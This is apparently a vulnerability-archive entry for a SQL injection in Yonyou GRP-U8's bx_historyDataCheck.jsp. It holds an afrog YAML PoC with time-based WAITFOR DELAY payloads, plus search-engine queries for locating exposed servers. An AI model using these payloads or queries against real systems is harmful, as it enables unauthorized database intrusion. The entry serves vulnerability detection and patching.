---
title: 'yonyou-grp-u8-bx_historyDataChecks-sqli: 用友GRP-U8 bx_historyDataCheck.jsp SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友GRP-U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-bx-historyDataChecks-sqli.yaml
biupoc_url: https://poc.biu.life/ti/vXXvHbne63V2XMmIaSXx1eo4JQSkL1GaDROxteTinWi9DCYZuIbNUWpgx0hoZNGjOOEqvBgL7b6-07TF8zBFKPUv0_qHwiwHFMgqWUEx3RG4Feu39a1LwIYaZ5Prlj_B2aTxbuk-
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20GRP-U8%20bx_historyDataCheck.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17795377.html
- https://stack.chaitin.com/techblog/detail/157
- https://www.secrss.com/articles/59147
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20GRP-U8%20bx_historyDataCheck.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2059537.html
- https://stack.chaitin.com/vuldb/detail/39c1e69a-ee6b-4c80-b740-644710182f5f
- https://github.com/MD-SEC/MDPOCS/blob/main/Yongyou_Grp_U8_bx_historyDataCheck_Sql_Poc.py
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-bx_historyDataChecks-sqli.yaml
- https://stack.chaitin.com/tool/detail/1232
---

# yonyou-grp-u8-bx_historyDataChecks-sqli: 用友GRP-U8 bx_historyDataCheck.jsp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vXXvHbne63V2XMmIaSXx1eo4JQSkL1GaDROxteTinWi9DCYZuIbNUWpgx0hoZNGjOOEqvBgL7b6-07TF8zBFKPUv0_qHwiwHFMgqWUEx3RG4Feu39a1LwIYaZ5Prlj_B2aTxbuk-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友GRP-U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友GRP-U8 /u8qx/bx_historyDataCheck.jsp SQL注入漏洞修复方法：https://security.yonyou.com/#/noticeInfo?id=379Fofa: app="用友-GRP-U8"Hunter: app.name="用友GRP-U8 OA"ZoomEye: app:"用友GRP-U8"

## PoC

```yaml
id: yonyou-grp-u8-bx_historyDataChecks-sqli

info:
  name: 用友GRP-U8 bx_historyDataCheck.jsp SQL注入漏洞
  author: Y3y1ng
  severity: high
  verified: true
  description: |-
    用友GRP-U8 /u8qx/bx_historyDataCheck.jsp SQL注入漏洞
    修复方法：https://security.yonyou.com/#/noticeInfo?id=379
    Fofa: app="用友-GRP-U8"
    Hunter: app.name="用友GRP-U8 OA"
    ZoomEye: app:"用友GRP-U8"
  reference:
    - https://mp.weixin.qq.com/s/BTDkd1y5J2-4BC9ilrdftA
  tags: yonyou,sqli
  created: 2023/09/22

rules:
  r0:
    request:
      method: POST
      path: /u8qx/bx_historyDataCheck.jsp
      body: userName=';WAITFOR DELAY '0:0:10'--&ysnd=&historyFlag=
    expression: response.status == 200 && response.latency <= 11000 &&  response.latency >= 10000
  r1:
    request:
      method: POST
      path: /u8qx/bx_historyDataCheck.jsp
      body: userName=';WAITFOR DELAY '0:0:6'--&ysnd=&historyFlag=
    expression: response.status == 200 && response.latency <= 7000 &&  response.latency >= 6000
  r2:
    request:
      method: POST
      path: /u8qx/bx_historyDataCheck.jsp
      body: userName=';WAITFOR DELAY '0:0:10'--&ysnd=&historyFlag=
    expression: response.status == 200 && response.latency <= 11000 &&  response.latency >= 10000
  r3:
    request:
      method: POST
      path: /u8qx/bx_historyDataCheck.jsp
      body: userName=';WAITFOR DELAY '0:0:6'--&ysnd=&historyFlag=
    expression: response.status == 200 && response.latency <= 7000 &&  response.latency >= 6000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_yonyou-grp-u8-bx-historydatachecks-sqli-用友grp-u8-bx-historydatacheck-jsp-sql注入漏洞.yaml`](../../pocs/2025/2025_yonyou-grp-u8-bx-historydatachecks-sqli-用友grp-u8-bx-historydatacheck-jsp-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-bx-historyDataChecks-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20GRP-U8%20bx_historyDataCheck.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17795377.html
- https://stack.chaitin.com/techblog/detail/157
- https://www.secrss.com/articles/59147
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20GRP-U8%20bx_historyDataCheck.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2059537.html
- https://stack.chaitin.com/vuldb/detail/39c1e69a-ee6b-4c80-b740-644710182f5f
- https://github.com/MD-SEC/MDPOCS/blob/main/Yongyou_Grp_U8_bx_historyDataCheck_Sql_Poc.py
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-bx_historyDataChecks-sqli.yaml
- https://stack.chaitin.com/tool/detail/1232
